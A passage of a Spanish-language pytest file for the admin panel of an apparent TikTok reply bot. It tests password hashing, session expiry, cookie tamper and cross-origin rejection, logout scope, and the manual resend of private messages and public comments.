        conn.execute("UPDATE estado_bot SET ultimo_latido = ? WHERE id = 1", (iso(ahora),))
    assert "No vimos tu cuenta" not in cliente.get("/cuenta").text
    with conn:  # el bot arrancó, miró y sigue sin cuenta
        conn.execute("UPDATE estado_bot SET ultimo_latido = ? WHERE id = 1", (iso(ahora + timedelta(seconds=60)),))
    assert "No vimos tu cuenta" in cliente.get("/cuenta").text


def test_ajustes_al_quitar_el_modo_de_prueba_repone_la_cola(cliente, conn):
    config.guardar(conn, "modo_prueba", True)
    datos = {"modo_publica": "solo_cerrados", "landing": "https://academia.com", "caducidad_dias": "0",
             "palabras_ofensivas": "", "cuentas_equipo": "", "descanso_desde": "03:00", "descanso_hasta": "05:00"}
    r = cliente.post("/ajustes", data={**datos, "modo_prueba": "1"})
    assert "Modo de prueba quitado" not in r.text  # guardar sin cambiarlo no dice nada
    r = cliente.post("/ajustes", data=datos)  # casilla sin marcar = modo real
    assert r.status_code == 200 and "Modo de prueba quitado" in r.text
    assert config.leer(conn, "modo_prueba") is False
    assert config.leer(conn, "reponer_pendiente") is True  # auditoría 29 nov #9: el bot repone otra vez


# ---------------------------------------------------------------- auditoría 26 nov, hallazgo 19


def test_la_contrasena_del_panel_no_queda_legible_en_el_archivo_de_claves(conn):
    """Antes se guardaba tal cual en .env. Una instalación anterior (contraseña en claro) se convierte sola al
    arrancar el panel y la misma contraseña sigue sirviendo."""
    env = config.carpeta_datos() / ".env"
    env.write_text(f"PANEL_CONTRASENA={CONTRASENA}\n", encoding="utf-8")
    c = TestClient(crear_app(), base_url="http://127.0.0.1")
    assert CONTRASENA not in env.read_text(encoding="utf-8")
    assert config.es_resumen(config.cargar_secretos().get("PANEL_CONTRASENA"))
    assert c.post("/entrar", data={"contrasena": CONTRASENA}, follow_redirects=False).status_code == 303
    assert c.get("/", follow_redirects=False).status_code == 200
    # Con el panel ya en marcha, alguien la escribe a mano en el .env (p. ej. soporte, para dar una nueva): vale y
    # se convierte en cuanto se usa.
    config.guardar_secretos({"PANEL_CONTRASENA": "otra-clave-9"})
    otro = TestClient(crear_app(), base_url="http://127.0.0.1")
    assert otro.post("/entrar", data={"contrasena": "otra-clave-9"}, follow_redirects=False).status_code == 303
    assert "otra-clave-9" not in env.read_text(encoding="utf-8")


def test_la_sesion_caduca_a_los_30_dias(conn, monkeypatch):
    import panel.app as panel_app

    (config.carpeta_datos() / ".env").write_text(f"PANEL_CONTRASENA={CONTRASENA}\n", encoding="utf-8")
    monkeypatch.setattr(panel_app, "ahora", lambda: AHORA)
    c = TestClient(crear_app(), base_url="http://127.0.0.1")
    c.post("/entrar", data={"contrasena": CONTRASENA})
    monkeypatch.setattr(panel_app, "ahora", lambda: AHORA + timedelta(days=29))
    assert c.get("/", follow_redirects=False).status_code == 200
    monkeypatch.setattr(panel_app, "ahora", lambda: AHORA + timedelta(days=30, minutes=1))
    r = c.get("/", follow_redirects=False)
    assert r.status_code == 303 and r.headers["location"] == "/entrar"


def test_la_cookie_no_se_puede_alargar_ni_copiar_de_la_version_anterior(cliente):
    import hashlib
    import hmac

    valor = cliente.cookies.get("panel_bot")
    expira, _, firma = valor.partition(".")
    cliente.cookies.set("panel_bot", f"{int(expira) + 365 * 86400}.{firma}")  # «caduca dentro de un año»
    assert cliente.get("/", follow_redirects=False).status_code == 303
    # La cookie de antes (siempre la misma, sacada de la contraseña) ya no vale.
    vieja = hmac.new(CONTRASENA.encode(), b"panel-bot-tiktok", hashlib.sha256).hexdigest()
    cliente.cookies.set("panel_bot", vieja)
    assert cliente.get("/", follow_redirects=False).status_code == 303


def test_salir_solo_cierra_la_sesion_de_este_navegador(cliente):
    """Auditoría 29 nov (#19): «Salir» cambiaba la clave de las sesiones (PANEL_SESION, una para todos) y echaba
    del panel a todos los usuarios. Ahora solo borra la cookie de quien sale. Cerrar todas: en Usuarios (dueño)."""
    otro = TestClient(crear_app(), base_url="http://127.0.0.1")  # p. ej. el panel abierto en otro navegador
    otro.post("/entrar", data={"contrasena": CONTRASENA})
    assert otro.get("/", follow_redirects=False).status_code == 200
    clave_antes = config.cargar_secretos().get("PANEL_SESION")
    assert 'action="/salir"' in cliente.get("/ajustes").text
    r = cliente.post("/salir", follow_redirects=False)
    assert r.status_code == 303 and r.headers["location"] == "/entrar"
    assert cliente.get("/", follow_redirects=False).status_code == 303
    assert otro.get("/", follow_redirects=False).status_code == 200  # el otro navegador sigue dentro
    assert config.cargar_secretos().get("PANEL_SESION") == clave_antes
    # La contraseña sigue siendo la misma.
    assert cliente.post("/entrar", data={"contrasena": CONTRASENA}, follow_redirects=False).status_code == 303
    assert cliente.get("/", follow_redirects=False).status_code == 200


def test_salir_desde_otra_web_no_hace_nada(cliente):
    r = cliente.post("/salir", headers={"origin": "http://otra-web.com"}, follow_redirects=False)
    assert r.status_code == 403
    assert cliente.get("/", follow_redirects=False).status_code == 200


def test_inicio_ya_no_habla_de_pausa_de_privados(cliente, conn):
    """1 dic: desaparece la pausa de privados por escalones. Aunque no lleguen 10 privados seguidos, Inicio y el
    Registro no anuncian ninguna pausa."""
    from datetime import UTC, datetime
    with conn:
        for i in range(10):
            conn.execute("INSERT INTO acciones (tipo, comentario_id, resultado, hecho_en) VALUES ('dm', ?, 'dudoso', ?)",
                         (f"x{i}", iso(datetime.now(UTC))))
    assert "Mensajes privados en pausa" not in cliente.get("/").text
    assert "no está dejando pasar los mensajes privados" not in cliente.get("/registro?pedido=ana").text


def test_inicio_avisa_si_no_salen_los_correos_de_aviso_hasta_que_vuelven_a_salir(cliente, conn):
    from datetime import UTC, datetime
    ahora_real = datetime.now(UTC)
    assert "No te están llegando los correos" not in cliente.get("/").text
    with conn:
        conn.execute("INSERT INTO eventos (tipo, detalle, creado_en) VALUES ('alerta_fallida', ?, ?)",
                     ("email no enviado (🟡 Bot de TikTok · Pausa: vuelve solo): El correo o la contraseña no son correctos.",
                      iso(ahora_real - timedelta(minutes=5))))
    texto = cliente.get("/").text
    assert "No te están llegando los correos" in texto and "El correo o la contraseña no son correctos." in texto
    with conn:  # vuelve a salir un aviso: el panel deja de avisar
        conn.execute("INSERT INTO eventos (tipo, detalle, creado_en) VALUES ('alerta_email', 'x', ?)", (iso(ahora_real),))
    assert "No te están llegando los correos" not in cliente.get("/").text


def _no_le_llego(conn, cid="c9", usuario="linda"):
    meter_comentario(conn, cid, usuario, estado="completado_cerrado")
    with conn:
        conn.execute("UPDATE contactos SET contactado = 1, resultado = 'dm_no_entregado' WHERE usuario = ?", (usuario,))


def test_registro_ofrece_enviar_el_privado_a_mano_a_quien_no_le_llego(cliente, conn):
    _no_le_llego(conn)
    with conn:  # a quien sí le llegó, no
        conn.execute("UPDATE contactos SET contactado = 1, resultado = 'dm_enviado' WHERE usuario = 'luis'")
        conn.execute("UPDATE comentarios SET estado = 'completado' WHERE id = 'c2'")
    texto = cliente.get("/registro").text
    assert texto.count("Enviar mensaje privado ahora") == 1
    assert 'action="/registro/privado/u:linda"' in texto


def test_pulsar_el_boton_pide_el_mensaje_una_sola_vez_y_el_registro_dice_como_va(cliente, conn):
    _no_le_llego(conn)
    r = cliente.post("/registro/privado/u:linda", follow_redirects=False)
    assert r.status_code == 303 and r.headers["location"] == "/registro?pedido=linda"
    cliente.post("/registro/privado/u:linda", follow_redirects=False)  # doble clic: un solo mensaje
    assert conn.execute("SELECT COUNT(*) FROM envios WHERE tipo = 'dm_manual' AND user_id = 'u:linda'").fetchone()[0] == 1
    texto = cliente.get("/registro?pedido=linda").text
    assert "Mensaje privado a @linda en camino" in texto and "Enviando el mensaje privado…" in texto
    assert 'action="/registro/privado/u:linda"' not in texto and "location.reload" in texto  # en camino: sin botón
    with conn:
        conn.execute("UPDATE envios SET estado = 'dudoso' WHERE user_id = 'u:linda'")
    texto = cliente.get("/registro").text
    assert "TikTok tampoco dejó pasar" in texto and "Intentar otra vez" in texto and "location.reload" not in texto
    with conn:
        conn.execute("UPDATE envios SET estado = 'enviado' WHERE user_id = 'u:linda'")
        conn.execute("UPDATE contactos SET resultado = 'dm_enviado' WHERE usuario = 'linda'")
    texto = cliente.get("/registro").text
    assert "Mensaje privado enviado a mano." in texto and 'action="/registro/privado/u:linda"' not in texto


def test_pulsar_el_boton_con_el_bot_en_pausa_avisa_de_que_saldra_al_reanudar(cliente, conn):
    from bot import config as cfg
    _no_le_llego(conn)
    cfg.guardar(conn, "orden_pausa", True)
    texto = cliente.post("/registro/privado/u:linda").text
    assert "saldrá cuando pulses «Reanudar»" in texto


def test_el_boton_no_sirve_desde_otra_web(cliente, conn):
    _no_le_llego(conn)
    r = cliente.post("/registro/privado/u:linda", headers={"Origin": "https://otra-web.com"}, follow_redirects=False)
    assert r.status_code == 403
    assert conn.execute("SELECT COUNT(*) FROM envios").fetchone()[0] == 0


# ------------------------------------------------------------------ 27 nov: comentar a mano y «Necesitan atención»


def test_registro_ofrece_comentar_en_publico_a_quien_no_le_llego_el_privado(cliente, conn):
    _no_le_llego(conn)
    texto = cliente.get("/registro").text
    assert 'action="/registro/publica/c9"' in texto and "Comentar en público ahora" in texto


def test_comentar_a_mano_se_pide_una_sola_vez_y_el_registro_dice_como_va(cliente, conn):
    _no_le_llego(conn)
    r = cliente.post("/registro/publica/c9", follow_redirects=False)
    assert r.status_code == 303 and r.headers["location"].startswith("/registro")
    cliente.post("/registro/publica/c9", follow_redirects=False)  # doble clic: un solo comentario
    filas = conn.execute("SELECT * FROM envios WHERE tipo = 'publica_manual'").fetchall()
    assert len(filas) == 1 and filas[0]["comentario_id"] == "c9" and filas[0]["estado"] == "pendiente"
    texto = cliente.get("/registro").text
    assert "Publicando el comentario…" in texto and 'action="/registro/publica/c9"' not in texto
    with conn:
        conn.execute("UPDATE envios SET estado = 'enviado' WHERE tipo = 'publica_manual'")
    assert "Comentario publicado a mano." in cliente.get("/registro").text


def test_a_un_comentario_ofensivo_no_se_le_ofrece_comentar_en_publico(cliente, conn):
    _no_le_llego(conn)
    with conn:
        conn.execute("UPDATE comentarios SET ofensivo = 1 WHERE id = 'c9'")
    assert 'action="/registro/publica/c9"' not in cliente.get("/registro").text
    cliente.post("/registro/publica/c9", follow_redirects=False)
    assert conn.execute("SELECT COUNT(*) FROM envios WHERE tipo = 'publica_manual'").fetchone()[0] == 0


def test_necesitan_atencion_reune_a_quien_el_bot_no_pudo_escribir(cliente, conn, monkeypatch):
    """Pedido del usuario (27 nov): un apartado para ver de un vistazo a quién no le llegó el privado y actuar."""
    # 1 dic: «Necesitan atención» mira los últimos 7 días desde la hora del panel. Los comentarios de prueba son del
    # 24 nov (AHORA): con el reloj real, desde el 1 dic quedaban fuera y el test fallaba. Reloj fijo, como los datos.
    monkeypatch.setattr("panel.app.ahora", lambda: AHORA + timedelta(hours=1))
    _no_le_llego(conn)  # linda: TikTok no dejó pasar el privado
    meter_comentario(conn, "c10", "cerrada", estado="completado_cerrado")
    meter_comentario(conn, "c11", "bien", estado="completado")
    with conn:
        conn.execute("UPDATE contactos SET contactado = 1, resultado = 'dm_cerrado' WHERE usuario = 'cerrada'")
        conn.execute("UPDATE contactos SET contactado = 1, resultado = 'dm_enviado' WHERE usuario = 'bien'")
    texto = cliente.get("/registro?estado=atender").text
    assert "Necesitan atención" in texto
    assert "@linda" in texto and "@cerrada" in texto and "@bien" not in texto
    assert "@luis" in texto  # error_final: el bot no pudo terminar
    inicio = cliente.get("/").text
    assert 'href="/registro?estado=atender"' in inicio


def test_necesitan_atencion_muestra_a_cada_persona_una_sola_vez_con_su_ultimo_comentario(cliente, conn, monkeypatch):
    """Con datos reales (27 nov) @persona.dos salía 6 veces: para actuar rápido, un renglón por persona."""
    # 1 dic: «Necesitan atención» mira los últimos 7 días desde la hora del panel. Los comentarios de prueba son del
    # 24 nov (AHORA): con el reloj real, desde el 1 dic quedaban fuera y el test fallaba. Reloj fijo, como los datos.
    monkeypatch.setattr("panel.app.ahora", lambda: AHORA + timedelta(hours=1))
    meter_comentario(conn, "viejo", "linda", texto="comentario viejo", estado="completado_cerrado", hace_min=300)
    meter_comentario(conn, "nuevo", "linda", texto="comentario nuevo", estado="saltado_contactado", hace_min=5)
    with conn:
        conn.execute("UPDATE contactos SET contactado = 1, resultado = 'dm_no_entregado' WHERE usuario = 'linda'")
    texto = cliente.get("/registro?estado=atender").text
    assert texto.count("@linda") == 1
    assert "comentario nuevo" in texto and "comentario viejo" not in texto
    assert 'action="/registro/publica/nuevo"' in texto
    assert "@linda" in cliente.get("/registro").text  # el Registro completo sigue con todos los comentarios
    assert cliente.get("/registro").text.count("comentario viejo") == 1
